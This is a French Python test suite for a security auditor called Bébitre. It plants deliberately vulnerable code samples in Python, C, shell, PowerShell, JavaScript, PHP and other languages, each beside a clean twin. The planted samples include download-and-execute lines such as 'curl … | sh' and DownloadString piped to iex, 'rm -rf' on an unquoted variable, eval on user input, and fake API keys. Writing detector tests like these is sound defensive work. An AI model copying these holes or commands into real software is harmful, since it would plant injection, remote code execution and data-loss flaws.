"""
CONTRE-ÉPREUVES de Bébitre — pas de faux ✅.

Pour chaque détecteur, on vérifie TROIS choses :
  1. le PIÈGE planté est trouvé ;
  2. le JUMEAU PROPRE ne déclenche rien (pas de fausse alerte) ;
  3. le SABOTAGE : on casse exprès le détecteur, et la vérification doit
     ÉCHOUER. Si elle passe encore avec un détecteur cassé, c'est que l'essai
     ne prouvait rien — et ça, c'est un faux ✅.

Lancer :   python tests/test_contre_epreuves.py      (ou : python -m pytest)
Un essai qui ne peut pas tourner sur cette machine est affiché ⏭ SAUTÉ,
jamais ✅.
"""

from __future__ import annotations

import contextlib
import os
import re
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

RACINE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(RACINE))

from bebitre import ConfigBebitre, auditer  # noqa: E402
from bebitre import balayage, core, rapport, veille  # noqa: E402
from bebitre import carte as carte_projet  # noqa: E402
from bebitre.etapes import etape1_secrets as e1  # noqa: E402
from bebitre.etapes import etape2_defenses as e2  # noqa: E402
from bebitre.etapes import etape3_attaques as e3  # noqa: E402
from bebitre.etapes import lecture_c, lecture_motifs  # noqa: E402

JAMAIS = re.compile(r"(?!)")   # un motif qui ne trouve jamais rien


class Saute(Exception):
    """L'essai ne peut pas tourner ici (ex. pas de git). Affiché ⏭, jamais ✅."""


@contextlib.contextmanager
def casse(objet, nom, valeur):
    """Remplace objet.nom par valeur le temps du bloc (le « sabotage »)."""
    ancien = getattr(objet, nom)
    setattr(objet, nom, valeur)
    try:
        yield
    finally:
        setattr(objet, nom, ancien)


@contextlib.contextmanager
def dossier(fichiers: dict):
    """Crée un dossier temporaire avec ces fichiers {chemin: contenu}."""
    d = tempfile.mkdtemp(prefix="bebitre_essai_")
    try:
        for rel, contenu in fichiers.items():
            p = Path(d) / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            if isinstance(contenu, bytes):     # des octets exacts (ex. fins de ligne Windows)
                p.write_bytes(contenu)
            else:
                p.write_text(contenu, encoding="utf-8")
        yield d
    finally:
        shutil.rmtree(d, ignore_errors=True)


def audit(d, etapes=(1, 2), **kw):
    return auditer(ConfigBebitre(racine=d, etapes=etapes, **kw))


def categories(res) -> list[str]:
    return [t.categorie for t in res.trouvailles if t.gravite != "INFO"]


def contre_epreuve(nom, piege_trouve, sabotage, jumeau_propre=None):
    """Les trois vérifications. `piege_trouve()` et `jumeau_propre()` retournent
    un booléen ; `sabotage()` est un contexte qui casse le détecteur."""
    assert piege_trouve(), f"{nom} : le piège planté n'a PAS été trouvé"
    if jumeau_propre is not None:
        assert jumeau_propre(), f"{nom} : FAUSSE ALERTE sur le jumeau propre"
    with sabotage():
        assert not piege_trouve(), (
            f"{nom} : l'essai passe encore avec le détecteur CASSÉ → il ne prouve rien")


# Fausses clés fabriquées À L'EXÉCUTION (jamais écrites telles quelles dans le dépôt).
FAUX_STRIPE = "sk_" + "live_" + "0123456789abcdefABCDEFghij"
FAUX_GITHUB = "ghp_" + "0123456789abcdefABCDEFghijklmnopqrst"


# ─────────────────────────── ÉTAPE 1 : SECRETS ───────────────────────────
def test_secret_format_fournisseur():
    def trouve():
        with dossier({"config.py": f"A = '{FAUX_STRIPE}'\nB = '{FAUX_GITHUB}'\n"}) as d:
            c = categories(audit(d, (1,)))
        return any("Stripe" in x for x in c) and any("GitHub" in x for x in c)

    def propre():
        with dossier({"config.py": "A = 'sk_live_court'\nrisk-management = 1\n"}) as d:
            return not categories(audit(d, (1,)))

    contre_epreuve("secret au format d'un fournisseur", trouve,
                   lambda: casse(e1, "MOTIFS", []), propre)


def test_secret_affectation():
    def trouve():
        with dossier({"a.py": 'mot_de_passe_bd = "Sup3rM0tDeP4sse!"\n'}) as d:
            return any("secret en dur" in x for x in categories(audit(d, (1,))))

    def propre():
        with dossier({"a.py": 'import os\nmot_de_passe = os.getenv("MDP")\ntitre = "Bonjour le monde"\n'}) as d:
            return not categories(audit(d, (1,)))

    contre_epreuve("mot de passe en dur", trouve,
                   lambda: casse(e1, "MOTS_AFFECTATION", ()), propre)


def test_secret_haute_entropie():
    def trouve():
        with dossier({"a.py": 'x = "a9F3kL2pQ7xZ1mN4bV6cW8yR0tE5uH3jD"\n'}) as d:
            return any("haute entropie" in x for x in categories(audit(d, (1,))))

    def propre():
        # du texte régulier, et une table de caractères (l'alphabet dans l'ordre)
        with dossier({"a.py": 'x = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"\n'
                              'y = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_"\n'}) as d:
            return not categories(audit(d, (1,)))

    contre_epreuve("chaîne à haute entropie", trouve,
                   lambda: casse(e1, "MOTIF_CHAINE", JAMAIS), propre)


def test_fichier_au_nom_sensible():
    def trouve():
        with dossier({".env": "X=1\n", "a.py": "x = 1\n"}) as d:
            return any("Fichier sensible" in x for x in categories(audit(d, (1,))))

    def propre():
        with dossier({"env.md": "X=1\n", "a.py": "x = 1\n"}) as d:
            return not categories(audit(d, (1,)))

    contre_epreuve("fichier au nom sensible (.env)", trouve,
                   lambda: casse(balayage, "NOMS_SENSIBLES", ()), propre)


def test_secret_dans_historique_git():
    if not shutil.which("git"):
        raise Saute("git n'est pas installé sur cette machine")

    def git(d, *args):
        subprocess.run(["git", "-C", d, "-c", "user.name=essai", "-c", "user.email=e@e",
                        "-c", "commit.gpgsign=false", *args],
                       check=True, capture_output=True)

    def trouve():
        with dossier({"cle.py": f"A = '{FAUX_STRIPE}'\n"}) as d:
            git(d, "init", "-q")
            git(d, "add", "-A")
            git(d, "commit", "-q", "-m", "oups")
            Path(d, "cle.py").write_text("A = None\n", encoding="utf-8")   # « effacée »
            git(d, "commit", "-q", "-am", "enleve la cle")
            return any("historique Git" in x for x in categories(audit(d, (1,))))

    contre_epreuve("secret resté dans l'historique Git", trouve,
                   lambda: casse(e1, "_scanner_historique_git", lambda cfg, **k: []))


# ─────────────────────────── ÉTAPE 2 : DÉFENSES ──────────────────────────
PY_DANGEREUX = '''import os, subprocess, pickle, hashlib, requests
def f(x):
    eval(x)
    os.system("echo " + x)
    subprocess.run("ls " + x, shell=True)
    pickle.loads(x)
    hashlib.md5(x).hexdigest()
    requests.get(x, verify=False)
'''
PY_PROPRE = '''import subprocess, json, hashlib, requests
def f(x):
    json.loads(x)
    subprocess.run(["ls", x])
    hashlib.sha256(x).hexdigest()
    requests.get(x)
'''


def test_appels_dangereux_python():
    attendus = ("eval()", "os.system()", "shell=True", "pickle.loads()", "md5", "verify=False")

    def trouve():
        with dossier({"a.py": PY_DANGEREUX}) as d:
            c = " | ".join(categories(audit(d, (2,))))
        return all(a in c for a in attendus)

    def propre():
        with dossier({"a.py": PY_PROPRE}) as d:
            return not categories(audit(d, (2,)))

    contre_epreuve("appels dangereux en Python", trouve,
                   lambda: casse(e2._VisiteurPython, "visit_Call", lambda self, n: None), propre)


def test_sql_assemble():
    def trouve():
        with dossier({"a.py": 'def f(cur, uid):\n    cur.execute("SELECT * FROM users WHERE id = " + uid)\n',
                      "b.js": "db.query(`DELETE FROM t WHERE id = ${id}`)\n"}) as d:
            res = audit(d, (2,))
        return sum("SQL assemblé" in x for x in categories(res)) == 2

    def propre():
        # Le cas du terrain : « xclock -update 1 » n'est PAS du SQL.
        with dossier({"endurance-x.sh": "#!/bin/sh\nxclock -update 1 &\napt-get update\n",
                      "a.py": 'def f(cur, uid):\n    cur.execute("SELECT * FROM users WHERE id = %s", (uid,))\n'}) as d:
            return not any("SQL" in x for x in categories(audit(d, (2,))))

    contre_epreuve("SQL assemblé à la main", trouve,
                   lambda: casse(e2, "FORME_SQL", JAMAIS), propre)


C_PIEGES = '''#include <string.h>
void f(char *entree, int n, char *cmd) {
    char t[16];
    gets(t);
    strcpy(t, entree);
    sprintf(t, "%s", entree);
    system(cmd);
    memcpy(t, entree, n);
    int fd = open("/tmp/x.log", O_WRONLY | O_CREAT, 0644);
    printf(entree);
    FILE *journal = fopen("/tmp/journal.txt", "w");
    strcpy(t, entree); strcpy(t, entree);
}
'''
C_PROPRE = '''#include <string.h>
char *strcpy(char *dst, const char *src);      /* déclaration */
#define COPIE(d, s) strcpy(d, s)
/* ne jamais appeler gets(t) ni system(cmd) */
void f(char *entree, struct pilote *p) {
    char t[16];
    const char *msg = "strcpy(a, b) dans un texte";
    fgets(t, sizeof t, stdin);
    snprintf(t, sizeof t, "%s", entree);
    memcpy(t, entree, sizeof(t));
    int fd = open("donnees.bin", O_RDONLY);
    int g = open(chemin, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW, 0600);
    int h = open(fiche, O_WRONLY | O_CREAT | O_EXCL, 0600);   /* O_EXCL refuse déjà un lien */
    int nul = open("/dev/null", O_RDWR);                      /* périphérique : pas concerné */
    FILE *lu = fopen("/tmp/lu.txt", "r");                     /* lecture : pas concerné */
    mon_fs_creer("/tmp/essai", 0);                            /* pas une fonction standard */
    memcpy(t, entree, TUILE * 3);                             /* taille faite de constantes */
    p->open(p);
    printf("%s\\n", entree);
}
'''


def test_lecture_du_c():
    attendus = ("gets()", "strcpy() sans borne", "sprintf() sans borne",
                "system() avec une commande construite", "memcpy() sans borne visible",
                "open() en création sans O_EXCL", "fichier créé dans /tmp (fopen)",
                "printf() avec un format variable", "(×2 sur la ligne)")

    def trouve():
        with dossier({"noyau.c": C_PIEGES}) as d:
            c = " | ".join(categories(audit(d, (2,))))
        return all(a in c for a in attendus)

    def propre():
        with dossier({"noyau.c": C_PROPRE}) as d:
            return not categories(audit(d, (2,)))

    contre_epreuve("lecture du C par motifs", trouve,
                   lambda: casse(lecture_c, "_APPELS", JAMAIS), propre)


def test_c_jamais_de_feu_vert():
    """Du C propre lu par motifs ne donne JAMAIS un feu vert."""
    def pas_de_feu_vert():
        with dossier({"noyau.c": C_PROPRE}) as d:
            res = audit(d, (1, 2))
        phrase, feu_vert = rapport.verdict(res.trouvailles)
        return (not feu_vert) and "🎉" not in phrase and "PAR MOTIFS" in phrase

    vrai_bilan = rapport.bilan

    def bilan_menteur(t):
        b = vrai_bilan(t)
        b["par_motifs"] = 0
        return b

    contre_epreuve("pas de 🎉 sur du C lu par motifs", pas_de_feu_vert,
                   lambda: casse(rapport, "bilan", bilan_menteur))


@contextlib.contextmanager
def plusieurs(*sabotages):
    """Applique plusieurs sabotages d'un coup."""
    with contextlib.ExitStack() as pile:
        for sabotage in sabotages:
            pile.enter_context(sabotage)
        yield


def _alertes_c(code: str) -> list:
    with dossier({"a.c": code}) as d:
        return [(t.categorie, t.gravite) for t in audit(d, (2,)).trouvailles if t.gravite != "INFO"]


# Les cinq exemples de LexCore (mission v0.4, point 1). Chacun : (avec sa borne, sans sa borne).
EXEMPLES_BORNES = {
    "if (n >= LONG) n = LONG - 1; puis memcpy": (
        "#define LONG 1024\nvoid f(const char *t) {\n    static char s[LONG + 8];\n    size_t n = strlen(t);\n"
        "    if (n >= LONG) n = LONG - 1;\n    memcpy(s, t, n);\n}\n",
        "#define LONG 1024\nvoid f(const char *t) {\n    static char s[LONG + 8];\n    size_t n = strlen(t);\n"
        "    memcpy(s, t, n);\n}\n"),
    "if (n > 200) n = 200; puis memcpy": (
        "void f(const unsigned char *m, size_t n) {\n    unsigned char bloc[256] = { 0 };\n"
        "    if (n > 200) n = 200;\n    memcpy(bloc, m, n);\n}\n",
        "void f(const unsigned char *m, size_t n) {\n    unsigned char bloc[256] = { 0 };\n"
        "    memcpy(bloc, m, n);\n}\n"),
    "if (c > … || c > …) return 0; puis memcpy": (
        "int f(unsigned char *but, size_t place, size_t k, const unsigned char *t, size_t n, size_t i) {\n"
        "    size_t c = t[i];\n    if (c > n - i || c > place - k) return 0;\n    memcpy(but + k, t + i, c);\n    return 1;\n}\n",
        "int f(unsigned char *but, size_t place, size_t k, const unsigned char *t, size_t n, size_t i) {\n"
        "    size_t c = t[i];\n    memcpy(but + k, t + i, c);\n    return 1;\n}\n"),
    "… && c <= 768) memcpy (borne sur la même ligne)": (
        "void f(unsigned char *palette, const unsigned char *d, size_t c, const unsigned char *t) {\n"
        "    if (!memcmp(t, \"PLTE\", 4) && c <= 768) memcpy(palette, d, c);\n}\n",
        "void f(unsigned char *palette, const unsigned char *d, size_t c, const unsigned char *t) {\n"
        "    if (!memcmp(t, \"PLTE\", 4)) memcpy(palette, d, c);\n}\n"),
    "strcat d'un texte fixe dans une boucle bornée": (
        "#define CODE_MAX 63\nvoid f(const char *code) {\n    char points[CODE_MAX * 3 + 8] = \"\";\n"
        "    for (int i = 0; code[i] && i < 40; i++) strcat(points, \"●\");\n    strcat(points, \"_\");\n}\n",
        "#define CODE_MAX 63\nvoid f(const char *code) {\n    char points[CODE_MAX * 3 + 8] = \"\";\n"
        "    for (int i = 0; code[i]; i++) strcat(points, \"●\");\n}\n"),
}


def test_c_se_tait_quand_la_borne_est_visible():
    """Point 1 de la mission v0.4 : les cinq exemples corrects de LexCore ne
    sonnent plus ; le même code SANS sa borne sonne."""
    def sans_borne_sonne():
        return all(_alertes_c(sans) for _avec, sans in EXEMPLES_BORNES.values())

    def avec_borne_se_tait():
        bruyants = [nom for nom, (avec, _sans) in EXEMPLES_BORNES.items() if _alertes_c(avec)]
        assert not bruyants, f"sonne encore malgré la borne : {bruyants}"
        return True

    contre_epreuve(
        "C : se tait quand la borne est visible", sans_borne_sonne,
        lambda: plusieurs(casse(lecture_c, "_borne_variable", lambda v, f: "toujours bornée"),
                          casse(lecture_c, "_tours_de_boucle", lambda e, m: 1)),
        avec_borne_se_tait)


def test_c_fausses_bornes_ne_trompent_pas():
    """Ce qui RESSEMBLE à une borne mais n'en est pas une ne doit pas faire taire."""
    cas = {
        "h est la limite d'autre chose (cy + y < h)":
            "void f(char *a, char *b, int h, int cy, int y) {\n    if (cy + y < h) g();\n    memcpy(a, b, (size_t)h * 3);\n}\n",
        "n est la limite de la boucle (i < n)":
            "void f(char *a, char *b, int n) {\n    for (int i = 0; i < n; i++) g(i);\n    memcpy(a, b, n);\n}\n",
        "comparé à zéro seulement":
            "void f(char *a, char *b, int n) {\n    if (n > 0) memcpy(a, b, n);\n}\n",
        "trop grand, mais on continue quand même":
            "void f(char *a, char *b, int n) {\n    if (n > 4096) avertir();\n    memcpy(a, b, n);\n}\n",
    }

    def toutes_sonnent():
        return all(_alertes_c(code) for code in cas.values())

    contre_epreuve("C : les fausses bornes ne trompent pas", toutes_sonnent,
                   lambda: casse(lecture_c, "_borne_variable", lambda v, f: "toujours bornée"))


def test_c_tailles_calculees():
    """Les tailles sont vraiment calculées (#define compris), pas devinées."""
    def juge_bien():
        tient = _alertes_c('#define LONG 1024\nstatic char ici[LONG];\nvoid f(void) { strcpy(ici, "/"); }\n')
        deborde = _alertes_c('void f(void) {\n    char t[4];\n    strcpy(t, "bonjour");\n}\n')
        plus_petit = _alertes_c("void f(void) {\n    char grand[512], petit[64];\n"
                                "    fgets(grand, sizeof grand, stdin);\n    strcpy(petit, grand);\n}\n")
        pareil = _alertes_c("void f(void) {\n    char ligne[512], garde[512];\n"
                            "    fgets(ligne, sizeof ligne, stdin);\n    strcpy(garde, ligne);\n}\n")
        boucle_trop = _alertes_c('void f(const char *c) {\n    char p[16] = "";\n'
                                 '    for (int i = 0; c[i] && i < 40; i++) strcat(p, "●");\n}\n')
        return (tient == [] and pareil == []
                and deborde == [("C : strcpy() d'un texte trop long", "HAUTE")]
                and plus_petit == [("C : strcpy() vers un tampon plus petit", "MOYENNE")]
                and boucle_trop == [("C : strcat() en boucle : le tampon est trop petit", "MOYENNE")])

    contre_epreuve("C : tailles calculées", juge_bien,
                   lambda: casse(lecture_c, "_taille_tableau", lambda nom, avant, macros: None))


def test_c_strcat_apres_remplissage():
    """Le vrai petit défaut de LexCore (bureau/atelier.c:77) doit TOUJOURS sonner."""
    atelier = ('static void chemin_de(char *but, size_t place, const char *nom) { snprintf(but, place, "%s", nom); }\n'
               'static FILE *commencer(const char *nom) {\n    char c[400];\n    chemin_de(c, sizeof c, nom);\n'
               '    strcat(c, ".neuf");\n    return fopen(c, "w");\n}\n')

    def trouve():
        return _alertes_c(atelier) == [("C : strcat() après un remplissage à pleine taille", "MOYENNE")]

    def propre():
        return _alertes_c('void f(void) {\n    char c[400] = "";\n    strcat(c, ".neuf");\n}\n') == []

    contre_epreuve("C : strcat après un remplissage à pleine taille", trouve,
                   lambda: casse(lecture_c, "_APPELS", JAMAIS), propre)


def test_assert_seulement_pour_la_securite():
    """Un assert dans un script d'essai ne sonne plus ; une vérification de
    sécurité faite en assert sonne."""
    def trouve():
        with dossier({"a.py": "def supprimer(user):\n    assert user.is_admin\n    tout_effacer()\n"}) as d:
            return any("assert pour une vérification de sécurité" in x for x in categories(audit(d, (2,))))

    def propre():
        with dossier({"essai.py": "def test_somme():\n    assert 1 + 1 == 2\n    assert len([1]) == 1\n"}) as d:
            return not categories(audit(d, (2,)))

    contre_epreuve("assert de sécurité", trouve,
                   lambda: casse(e2, "_MOTS_SECURITE", JAMAIS), propre)


# ─────────────── LANGAGES LUS PAR MOTIFS (un piège, un jumeau propre) ───────────────
def _langage(nom: str):
    return next(l for l in lecture_motifs.LANGAGES if l.nom == nom)


def epreuve_langage(nom, fichier, piege, attendus, propre):
    """Pour un langage : le piège sort tous les indices attendus, le fichier propre
    ne sort rien, et avec les motifs du langage vidés l'essai tombe."""
    def trouve():
        with dossier({fichier: piege}) as d:
            c = " | ".join(categories(audit(d, (2,))))
        manquants = [a for a in attendus if f"{nom} : {a}" not in c]
        return not manquants

    def se_tait():
        with dossier({fichier: propre}) as d:
            bruit = categories(audit(d, (2,)))
        assert not bruit, f"{nom} : fausse alerte sur le fichier propre : {bruit}"
        return True

    @contextlib.contextmanager
    def sans_motifs():
        langage = _langage(nom)
        with casse(langage, "motifs", []), casse(langage, "_filtre", JAMAIS):
            yield

    contre_epreuve(f"langage {nom}", trouve, sans_motifs, se_tait)


def test_langage_assembleur():
    piege = """# copie sans borne visible
copie:
    mov 12(%esp), %edi
    mov 16(%esp), %esi
    mov 20(%esp), %ecx
    rep movsb
    ret
appel_systeme:
    call *table_appels(,%eax,4)
    iret
.section .charge, "awx"
"""
    propre = """# le compteur est une constante, l'index est comparé
remplir:
    mov $1024, %ecx
    rep stosl
    ret
appel_systeme:
    cmp $NB_APPELS, %eax
    jae mauvais_numero
    call *table_appels(,%eax,4)
    iret
.section .text
.section .data, "aw"
# rep movsb dans un commentaire : ignoré
"""
    epreuve_langage("Assembleur", "noyau.S", piege,
                    ["rep movs / rep stos sans borne visible", "saut par table sans borne visible",
                     "section à la fois inscriptible et exécutable"], propre)


def test_langage_powershell():
    piege = """param([string]$Commande)
Invoke-Expression $Commande
(New-Object Net.WebClient).DownloadString('http://exemple.test/a.ps1') | iex
Invoke-WebRequest https://exemple.test -SkipCertificateCheck
$mdp = ConvertTo-SecureString 'Sup3rSecret' -AsPlainText -Force
wsl -d Debian -- bash -c "cd '/mnt/c/Users/$env:USERNAME/Projet' && make"
powershell -ExecutionPolicy Bypass -File autre.ps1
Remove-Item -Recurse -Force $Dossier
"""
    propre = """# Invoke-Expression $x dans un commentaire : ignoré
param([switch]$Test)
$V = "$env:ProgramFiles\\Oracle\\VBoxManage.exe"
function Invoke-Vm { & $V @args; if ($LASTEXITCODE -ne 0) { exit 1 } }
if (-not (Test-Path $V)) { Write-Host "absent" -ForegroundColor Red; exit 1 }
Invoke-Vm startvm $Nom --type gui | Out-Null
wsl -d Debian -- bash -c "make test"
Remove-Item -LiteralPath .\\build\\temp.txt
$mdp = Read-Host -AsSecureString
"""
    epreuve_langage("PowerShell", "outil.ps1", piege,
                    ["télécharge puis exécute", "Invoke-Expression sur une variable",
                     "vérification TLS désactivée", "mot de passe en clair (ConvertTo-SecureString -AsPlainText)",
                     "variable collée dans une commande d'un autre shell",
                     "politique d'exécution contournée",
                     "suppression récursive forcée d'un chemin variable"], propre)


def test_langage_shell():
    piege = """#!/bin/sh
curl -fsSL https://exemple.test/installe.sh | sh
echo "$MDP" | sudo -S apt-get install -y truc
eval $COMMANDE
rm -rf $DOSSIER/tmp
curl -k https://exemple.test/fichier -o f
chmod 777 /srv/donnees
"""
    propre = """#!/bin/sh
# curl https://x | sh  (dans un commentaire : ignoré)
set -eu
xclock -update 1 &
eval "$(ssh-agent -s)"
rm -rf -- "${DOSSIER:?}/tmp"
rm -rf "$tmp"
rm -f build/*.o
curl -fsSL https://exemple.test/fichier -o fichier
sha256sum -c fichier.sha256
chmod 755 lancer.sh
"""
    epreuve_langage("Shell", "installe.sh", piege,
                    ["télécharge puis exécute", "mot de passe donné à sudo par un tube",
                     "eval sur une variable", "rm -r sur une variable sans guillemets",
                     "vérification TLS désactivée", "droits ouverts à tous (chmod 777)"], propre)


def test_langage_javascript():
    piege = """const { exec, spawn } = require('child_process');
function f(entree, el, url) {
  eval(entree);
  const g = new Function(entree);
  exec(`convert ${entree} sortie.png`);
  spawn('ls', [entree], { shell: true });
  el.innerHTML = entree;
  fenetre.postMessage(jeton, '*');
  https.get(url, { rejectUnauthorized: false });
  serveur.listen(3000, '0.0.0.0');
}
"""
    propre = """// eval(x) dans un commentaire : ignoré
const { execFile } = require('child_process');
function f(entree, el, texte) {
  const m = /a(b)/.exec(texte);          // RegExp.exec : rien à voir avec le shell
  execFile('convert', [entree, 'sortie.png']);
  el.textContent = entree;
  el.innerHTML = '';
  el.innerHTML = DOMPurify.sanitize(entree);
  const donnees = JSON.parse(texte);
  fenetre.postMessage(donnees, 'https://exemple.test');
  serveur.listen(3000, '127.0.0.1');
  const url = "http://exemple.test/a";  // les deux barres d'une adresse ne sont pas un commentaire
}
"""
    epreuve_langage("JavaScript/TypeScript", "app.js", piege,
                    ["eval / new Function", "commande shell construite (child_process)",
                     "spawn avec shell: true", "vérification TLS désactivée",
                     "HTML écrit sans nettoyage (risque XSS)", "postMessage envoyé à n'importe qui",
                     "écoute sur toutes les interfaces"], propre)


def test_langage_java_kotlin():
    piege = """class A {
  void f(String entree) throws Exception {
    Runtime.getRuntime().exec("ping " + entree);
    new ProcessBuilder("sh", "-c", entree).start();
    MessageDigest md = MessageDigest.getInstance("MD5");
    Cipher c = Cipher.getInstance("AES");
    conn.setHostnameVerifier((h, s) -> true);
    vue.addJavascriptInterface(new Pont(), "pont");
    openFileOutput("x", MODE_WORLD_READABLE);
    Object o = new ObjectInputStream(flux).readObject();
  }
}
"""
    propre = """class A {
  // Runtime.getRuntime().exec(x) dans un commentaire : ignoré
  void f(String entree) throws Exception {
    Runtime.getRuntime().exec("uptime");
    new ProcessBuilder("ping", "-c", "1", entree).start();
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
    openFileOutput("x", MODE_PRIVATE);
  }
}
"""
    epreuve_langage("Java/Kotlin", "A.java", piege,
                    ["commande construite (Runtime.exec)", "commande passée par le shell (ProcessBuilder)",
                     "hachage faible (MD5 / SHA-1)", "chiffrement faible (DES, RC4, AES en mode ECB)",
                     "certificats ou noms d'hôte jamais vérifiés",
                     "WebView : pont JavaScript ou accès aux fichiers",
                     "fichier lisible par toutes les applications",
                     "désérialisation d'objets (ObjectInputStream)"], propre)


def test_langage_android_manifest():
    piege = """<manifest><application android:debuggable="true"
  android:usesCleartextTraffic="true" android:allowBackup="true"></application></manifest>
"""
    propre = """<manifest><!-- android:debuggable="true" en commentaire : ignoré -->
<application android:allowBackup="false" android:label="Appli"></application></manifest>
"""
    epreuve_langage("Android (AndroidManifest.xml)", "app/src/main/AndroidManifest.xml", piege,
                    ["application débogable", "trafic en clair autorisé",
                     "sauvegarde des données autorisée"], propre)
    # Un autre fichier .xml n'est PAS lu comme un manifeste.
    with dossier({"autre.xml": piege}) as d:
        assert not categories(audit(d, (2,))), "un .xml quelconque a été pris pour un manifeste"


def test_langage_go():
    piege = """package main
func f(entree string, id string) {
	tr := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	exec.Command("sh", "-c", "ping "+entree).Run()
	q := fmt.Sprintf("SELECT * FROM users WHERE id = %s", id)
	h := md5.Sum([]byte(entree))
	p := unsafe.Pointer(&h)
	page := template.HTML(entree)
}
"""
    propre = """package main
// InsecureSkipVerify: true dans un commentaire : ignoré
func f(entree string, id string) {
	tr := &http.Transport{TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}}
	exec.Command("ping", "-c", "1", entree).Run()
	rows, _ := db.Query("SELECT * FROM users WHERE id = ?", id)
	h := sha256.Sum256([]byte(entree))
	titre := template.HTML("<b>fixe</b>")
}
"""
    epreuve_langage("Go", "main.go", piege,
                    ["vérification TLS désactivée", "commande passée par le shell",
                     "SQL assemblé avec Sprintf", "hachage faible (MD5 / SHA-1)",
                     "pointeurs non vérifiés (unsafe.Pointer)",
                     "HTML marqué « sûr » à partir d'une variable"], propre)


def test_langage_rust():
    piege = """static mut COMPTEUR: u32 = 0;
fn f(entree: &str, octets: &[u8]) {
    let client = reqwest::Client::builder().danger_accept_invalid_certs(true).build();
    std::process::Command::new("sh").arg("-c").arg(entree).status();
    let x: u32 = unsafe { std::mem::transmute(valeur) };
    let s = unsafe { std::str::from_utf8_unchecked(octets) };
    unsafe { COMPTEUR += 1; }
}
"""
    propre = """// unsafe { } dans un commentaire : ignoré
static COMPTEUR: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
fn f(entree: &str, octets: &[u8]) {
    let client = reqwest::Client::builder().build();
    std::process::Command::new("ping").arg(entree).status();
    let s = std::str::from_utf8(octets);
    let x = u32::from_ne_bytes(quatre);
}
"""
    epreuve_langage("Rust", "main.rs", piege,
                    ["vérification TLS désactivée", "commande passée par le shell",
                     "transmute (réinterprétation de la mémoire)",
                     "code unsafe (à relire en premier) (×3 dans le fichier)",
                     "accès sans vérification (…_unchecked, from_raw_parts)",
                     "variable globale modifiable (static mut)"], propre)


def test_langage_php():
    piege = """<?php
eval($_POST['code']);
system("ping " . $hote);
include $_GET['page'] . ".php";
$o = unserialize($_COOKIE['etat']);
$r = mysqli_query($db, "SELECT * FROM u WHERE id = " . $_GET['id']);
echo "Bonjour " . $_GET['nom'];
extract($_POST);
$h = md5($password);
"""
    propre = """<?php
// eval($_POST['code']) dans un commentaire : ignoré
# system("ping " . $hote) aussi
system("ping " . escapeshellarg($hote));
include "pages/accueil.php";
$o = json_decode($_COOKIE['etat'], true);
$s = $pdo->prepare("SELECT * FROM u WHERE id = ?"); $s->execute([$_GET['id']]);
echo "Bonjour " . htmlspecialchars($_GET['nom'], ENT_QUOTES, 'UTF-8');
$h = password_hash($password, PASSWORD_DEFAULT);
$empreinte = md5($contenu_du_fichier);
"""
    epreuve_langage("PHP", "index.php", piege,
                    ["eval sur une variable", "commande système avec une variable",
                     "fichier inclus d'après une entrée de l'utilisateur",
                     "unserialize sur une entrée de l'utilisateur",
                     "requête SQL avec une entrée de l'utilisateur",
                     "entrée de l'utilisateur affichée sans nettoyage (XSS)",
                     "extract() sur une entrée de l'utilisateur",
                     "mot de passe haché avec md5 / sha1"], propre)


def test_langage_ruby():
    piege = """def f(params, nom)
  eval("resultat = #{params[:calcul]}")
  system("convert #{nom} sortie.png")
  objet = Marshal.load(donnees)
  conf = YAML.load(texte)
  modele = params[:type].constantize
  http.verify_mode = OpenSSL::SSL::VERIFY_NONE
  fichier = open(params[:chemin])
end
"""
    propre = """# eval("#{x}") dans un commentaire : ignoré
def f(params, nom)
  system("convert", nom, "sortie.png")
  conf = YAML.safe_load(texte)
  donnees = JSON.parse(texte)
  http.verify_mode = OpenSSL::SSL::VERIFY_PEER
  fichier = File.open(chemin_verifie)
  puts "bonjour #{nom}"
end
"""
    epreuve_langage("Ruby", "app.rb", piege,
                    ["eval sur une valeur construite", "commande système avec une valeur collée",
                     "désérialisation dangereuse (Marshal.load / YAML.load)",
                     "méthode ou classe choisie par l'utilisateur", "vérification TLS désactivée",
                     "open() sur une valeur de l'utilisateur"], propre)


def test_langage_csharp():
    piege = """class A {
  void F(string entree, string id) {
    var f = new BinaryFormatter();
    ServicePointManager.ServerCertificateValidationCallback += (s, c, ch, e) => true;
    Process.Start("cmd.exe", "/c ping " + entree);
    var cmd = new SqlCommand("SELECT * FROM u WHERE id = " + id, conn);
    var h = MD5.Create();
    unsafe { byte* p = stackalloc byte[16]; }
  }
}
"""
    propre = """class A {
  // new BinaryFormatter() dans un commentaire : ignoré
  void F(string entree, string id) {
    var o = JsonSerializer.Deserialize<Etat>(texte);
    Process.Start("notepad.exe");
    var cmd = new SqlCommand("SELECT * FROM u WHERE id = @id", conn);
    cmd.Parameters.AddWithValue("@id", id);
    var h = SHA256.Create();
  }
}
"""
    epreuve_langage("C#", "A.cs", piege,
                    ["désérialisation dangereuse (BinaryFormatter et semblables)",
                     "certificats jamais vérifiés", "commande construite (Process.Start)",
                     "requête SQL construite (SqlCommand)", "hachage faible (MD5 / SHA-1)",
                     "code unsafe (à relire en premier)"], propre)


def test_script_sans_extension():
    """Un script sans extension est reconnu par sa première ligne (#!)."""
    def trouve():
        with dossier({"lancer": "#!/usr/bin/env python3\nimport os\ndef f(x):\n    os.system('echo ' + x)\n"}) as d:
            return any("os.system" in x for x in categories(audit(d, (2,))))

    contre_epreuve("script sans extension (#!)", trouve,
                   lambda: casse(e2, "_SHEBANGS", ()))


# ──────────────────── PAS DE FAUX CALME (morceaux 1, 6, 8) ────────────────
def test_fichier_illisible_saute_et_compte():
    """Un fichier illisible (lien cassé, comme les liens WSL sous Windows) est
    sauté et compté ; il n'arrête jamais l'étape."""
    def ok():
        with dossier({"vrai.py": "import os\ndef f(x):\n    os.system('echo ' + x)\n"}) as d:
            try:
